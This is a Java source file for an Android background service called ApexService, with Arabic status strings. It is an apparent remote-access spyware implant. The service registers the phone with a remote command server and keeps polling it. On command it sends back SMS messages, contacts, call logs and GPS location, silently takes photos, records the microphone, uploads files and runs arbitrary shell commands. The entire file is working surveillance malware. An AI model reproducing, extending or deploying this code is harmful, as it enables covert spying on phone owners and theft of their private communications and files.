package apx.apex;

import android.app.*;
import android.content.*;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.graphics.ImageFormat;
import android.hardware.Camera;
import android.location.Location;
import android.location.LocationManager;
import android.media.MediaRecorder;
import android.net.Uri;
import android.os.*;
import android.provider.*;
import android.telephony.TelephonyManager;
import android.util.Base64;

import org.json.JSONObject;

import java.io.*;
import java.util.*;

public class ApexService extends Service {
    private String uid, token;
    private volatile boolean alive = true;
    private MediaRecorder recorder;

    @Override
    public void onCreate() {
        super.onCreate();
        startForeground(1, notify("APEX", "الخدمة تعمل"));
        uid = deviceId();
        new Thread(this::loop).start();
    }

    private Notification notify(String title, String body) {
        String ch = "apex";
        if (Build.VERSION.SDK_INT >= 26) {
            NotificationManager nm = getSystemService(NotificationManager.class);
            nm.createNotificationChannel(new NotificationChannel(ch, "APEX",
                    NotificationManager.IMPORTANCE_LOW));
        }
        Notification.Builder b = Build.VERSION.SDK_INT >= 26
                ? new Notification.Builder(this, ch) : new Notification.Builder(this);
        return b.setContentTitle(title).setContentText(body)
                .setSmallIcon(android.R.drawable.stat_sys_download_done)
                .setOngoing(true).build();
    }

    private String deviceId() {
        SharedPreferences sp = getSharedPreferences("apex", MODE_PRIVATE);
        String v = sp.getString("uid", null);
        if (v == null) {
            String base = Settings.Secure.getString(getContentResolver(), Settings.Secure.ANDROID_ID);
            v = (base == null ? "dev" : base) + "-" + Long.toHexString(new Random().nextLong());
            sp.edit().putString("uid", v).apply();
        }
        return v;
    }

    private void loop() {
        while (alive) {
            try {
                if (token == null) register();
                else poll();
            } catch (Exception ignored) { }
            sleep(Config.POLL * 1000L);
        }
    }

    private void register() throws Exception {
        JSONObject o = new JSONObject();
        o.put("uid", uid);
        o.put("model", Build.MODEL);
        o.put("brand", Build.BRAND);
        o.put("sdk", String.valueOf(Build.VERSION.SDK_INT));
        o.put("ver", Build.VERSION.RELEASE);
        JSONObject r = new JSONObject(Http.post(Config.HOST + "/api/register", o.toString()));
        token = r.getString("token");
    }

    private void poll() throws Exception {
        JSONObject r = new JSONObject(Http.get(
                Config.HOST + "/api/poll?uid=" + Uri.encode(uid) + "&token=" + token));
        if (r.isNull("cmd")) return;
        int id = r.getInt("id");
        String out;
        try {
            out = exec(r.getString("cmd"), r.optString("args", ""));
        } catch (Exception e) {
            out = "خطأ: " + e;
        }
        JSONObject res = new JSONObject();
        res.put("uid", uid);
        res.put("token", token);
        res.put("id", id);
        res.put("body", out == null ? "" : out);
        Http.post(Config.HOST + "/api/result", res.toString());
    }

    private String exec(String cmd, String args) throws Exception {
        switch (cmd) {
            case "ping": return "pong " + new Date();
            case "info": return info();
            case "sms": return sms();
            case "contacts": return contacts();
            case "calllog": return calllog();
            case "apps": return apps();
            case "loc": return location();
            case "cam": return camera();
            case "mic": return mic(args);
            case "ls": return list(args);
            case "dl": return download(args);
            case "ul": return upload(args);
            case "shell": return shell(args);
            case "toast": return toast(args);
            case "open": return open(args);
            case "vib": return vibrate();
            case "notif": return notif(args);
            default: return "أمر غير معروف: " + cmd;
        }
    }

    private String info() {
        StringBuilder sb = new StringBuilder();
        sb.append("الموديل: ").append(Build.MODEL).append('\n');
        sb.append("الشركة: ").append(Build.BRAND).append('\n');
        sb.append("أندرويد: ").append(Build.VERSION.RELEASE)
          .append(" (SDK ").append(Build.VERSION.SDK_INT).append(")\n");
        sb.append("المعالج: ").append(Build.HARDWARE).append('\n');
        sb.append("UID: ").append(uid).append('\n');
        try {
            TelephonyManager tm = (TelephonyManager) getSystemService(TELEPHONY_SERVICE);
            if (tm != null) sb.append("المشغل: ").append(tm.getNetworkOperatorName()).append('\n');
        } catch (Exception ignored) { }
        return sb.toString();
    }

    private String sms() {
        StringBuilder sb = new StringBuilder();
        Cursor c = getContentResolver().query(Uri.parse("content://sms/inbox"), null, null, null,
                "date DESC");
        if (c == null) return "لا صلاحية";
        int n = 0;
        while (c.moveToNext() && n++ < 60) {
            sb.append("[").append(c.getString(c.getColumnIndexOrThrow("address"))).append("] ")
              .append(c.getString(c.getColumnIndexOrThrow("body"))).append('\n');
        }
        c.close();
        return sb.toString();
    }

    private String contacts() {
        StringBuilder sb = new StringBuilder();
        Cursor c = getContentResolver().query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                null, null, null, null);
        if (c == null) return "لا صلاحية";
        int n = 0;
        while (c.moveToNext() && n++ < 200) {
            sb.append(c.getString(c.getColumnIndexOrThrow(
                    ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME))).append(" : ")
              .append(c.getString(c.getColumnIndexOrThrow(
                    ContactsContract.CommonDataKinds.Phone.NUMBER))).append('\n');
        }
        c.close();
        return sb.toString();
    }

    private String calllog() {
        StringBuilder sb = new StringBuilder();
        Cursor c = getContentResolver().query(CallLog.Calls.CONTENT_URI, null, null, null,
                "date DESC");
        if (c == null) return "لا صلاحية";
        int n = 0;
        while (c.moveToNext() && n++ < 100) {
            sb.append(c.getString(c.getColumnIndexOrThrow(CallLog.Calls.NUMBER))).append(" | ")
              .append(c.getString(c.getColumnIndexOrThrow(CallLog.Calls.TYPE))).append(" | ")
              .append(c.getString(c.getColumnIndexOrThrow(CallLog.Calls.DURATION)))
              .append("s\n");
        }
        c.close();
        return sb.toString();
    }

    private String apps() {
        StringBuilder sb = new StringBuilder();
        PackageManager pm = getPackageManager();
        for (android.content.pm.ApplicationInfo a : pm.getInstalledApplications(0)) {
            sb.append(a.packageName).append('\n');
        }
        return sb.toString();
    }

    private String location() {
        try {
            LocationManager lm = (LocationManager) getSystemService(LOCATION_SERVICE);
            Location best = null;
            for (String p : lm.getProviders(true)) {
                Location l = lm.getLastKnownLocation(p);
                if (l != null && (best == null || l.getTime() > best.getTime())) best = l;
            }
            if (best == null) return "لا موقع متاح";
            return best.getLatitude() + "," + best.getLongitude() + "\n"
                    + "https://maps.google.com/?q=" + best.getLatitude() + "," + best.getLongitude();
        } catch (Exception e) { return "خطأ: " + e; }
    }

    private String camera() throws Exception {
        Camera cam = Camera.open(0);
        final File out = new File(getCacheDir(), "cam_" + System.currentTimeMillis() + ".jpg");
        cam.setPreviewTexture(new android.graphics.SurfaceTexture(0));
        cam.startPreview();
        final Object lock = new Object();
        final boolean[] done = {false};
        cam.takePicture(null, null, (data, c) -> {
            try (FileOutputStream fos = new FileOutputStream(out)) { fos.write(data); }
            catch (Exception ignored) { }
            c.release();
            synchronized (lock) { done[0] = true; lock.notify(); }
        });
        synchronized (lock) { if (!done[0]) lock.wait(8000); }
        return uploadFile(out);
    }

    private String mic(String args) throws Exception {
        int secs = 10;
        try { secs = Math.min(60, Integer.parseInt(args.trim())); } catch (Exception ignored) { }
        File out = new File(getCacheDir(), "mic_" + System.currentTimeMillis() + ".m4a");
        recorder = new MediaRecorder();
        recorder.setAudioSource(MediaRecorder.AudioSource.MIC);
        recorder.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4);
        recorder.setAudioEncoder(MediaRecorder.AudioEncoder.AAC);
        recorder.setOutputFile(out.getAbsolutePath());
        recorder.prepare();
        recorder.start();
        sleep(secs * 1000L);
        recorder.stop();
        recorder.release();
        recorder = null;
        return uploadFile(out);
    }

    private String list(String path) {
        File dir = new File(path.isEmpty() ? "/sdcard" : path);
        File[] items = dir.listFiles();
        if (items == null) return "لا يمكن قراءة: " + dir;
        StringBuilder sb = new StringBuilder(dir.getAbsolutePath()).append('\n');
        Arrays.sort(items, Comparator.comparing(File::getName));
        for (File f : items) {
            sb.append(f.isDirectory() ? "d " : "- ").append(f.getName())
              .append("  ").append(f.length()).append('\n');
        }
        return sb.toString();
    }

    private String download(String path) throws Exception {
        File f = new File(path);
        if (!f.exists()) return "غير موجود: " + path;
        return uploadFile(f);
    }

    private String upload(String path) throws Exception {
        File f = new File(path);
        if (!f.exists()) return "غير موجود: " + path;
        return uploadFile(f);
    }

    private String uploadFile(File f) throws Exception {
        Map<String, String> fields = new HashMap<>();
        fields.put("uid", uid);
        fields.put("token", token);
        fields.put("name", f.getName());
        Http.upload(Config.HOST + "/api/upload", fields, f);
        return "تم الرفع: " + f.getName() + " (" + f.length() + " بايت)";
    }

    private String shell(String cmd) throws Exception {
        Process p = Runtime.getRuntime().exec(new String[]{"/system/bin/sh", "-c", cmd});
        BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream()));
        StringBuilder sb = new StringBuilder();
        String line;
        while ((line = br.readLine()) != null) sb.append(line).append('\n');
        p.waitFor();
        return sb.toString();
    }

    private String toast(String msg) {
        final String m = msg;
        new Handler(Looper.getMainLooper()).post(() ->
                Toast.makeText(getApplicationContext(), m, Toast.LENGTH_LONG).show());
        return "تم";
    }

    private String open(String url) {
        Intent i = new Intent(Intent.ACTION_VIEW, Uri.parse(url));
        i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
        startActivity(i);
        return "تم فتح: " + url;
    }

    private String vibrate() {
        Vibrator v = (Vibrator) getSystemService(VIBRATOR_SERVICE);
        if (v == null) return "لا مدقق";
        v.vibrate(1500);
        return "اهتزاز";
    }

    private String notif(String text) {
        NotificationManager nm = (NotificationManager) getSystemService(NOTIFICATION_SERVICE);
        nm.notify((int) System.currentTimeMillis(), notify("APEX", text));
        return "تم";
    }

    private void sleep(long ms) {
        try { Thread.sleep(ms); } catch (InterruptedException ignored) { }
    }

    @Override
    public IBinder onBind(Intent i) { return null; }

    @Override
    public void onDestroy() {
        alive = false;
        super.onDestroy();
    }
}